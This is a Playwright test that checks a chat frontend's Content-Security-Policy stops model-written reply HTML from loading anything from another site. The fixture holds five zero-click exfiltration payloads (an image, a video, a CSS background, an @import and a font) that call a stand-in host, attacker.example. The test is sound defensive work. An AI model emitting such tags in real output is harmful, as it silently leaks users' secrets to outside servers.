import { test, expect } from '@playwright/test';

// A reply is model text rendered as HTML, and the model may have read a secret.
// Nothing in that HTML may load from another site: the URL would carry the
// secret out the moment the reply renders, with no click. DOMPurify keeps
// these elements, so the page's Content-Security-Policy has to refuse them.
// Needs only the frontend dev server (pnpm -C frontend dev).

declare global {
  interface Window {
    blockedLoads: string[];
  }
}

const ATTACKER = 'https://attacker.example';

// One remote load per kind the policy must refuse: image, media, CSS image,
// stylesheet import and font.
const REPLY_HTML = `
  <img src="${ATTACKER}/img?k=1">
  <video src="${ATTACKER}/video?k=2" preload="auto"></video>
  <div style="width:10px;height:10px;background-image:url(${ATTACKER}/bg?k=3)"></div>
  <style>@import url("${ATTACKER}/css?k=4");</style>
  <style>@font-face { font-family: Leak; src: url("${ATTACKER}/font?k=5"); }</style>
  <span style="font-family: Leak">x</span>
`;
const REMOTE_LOADS = 5;

test('HTML in a reply loads nothing from another site', async ({ page }) => {
  const outbound: string[] = [];
  await page.route(`${ATTACKER}/**`, (route) => {
    outbound.push(route.request().url());
    return route.abort();
  });
  await page.goto('/');
  await page.evaluate(() => {
    window.blockedLoads = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      window.blockedLoads.push(event.blockedURI);
    });
  });

  await page.evaluate((html) => {
    const reply = document.createElement('div');
    reply.innerHTML = html;
    document.body.append(reply);
  }, REPLY_HTML);

  await page.waitForFunction((count) => window.blockedLoads.length >= count, REMOTE_LOADS, {
    timeout: 10_000,
  });
  expect(outbound).toEqual([]);
});
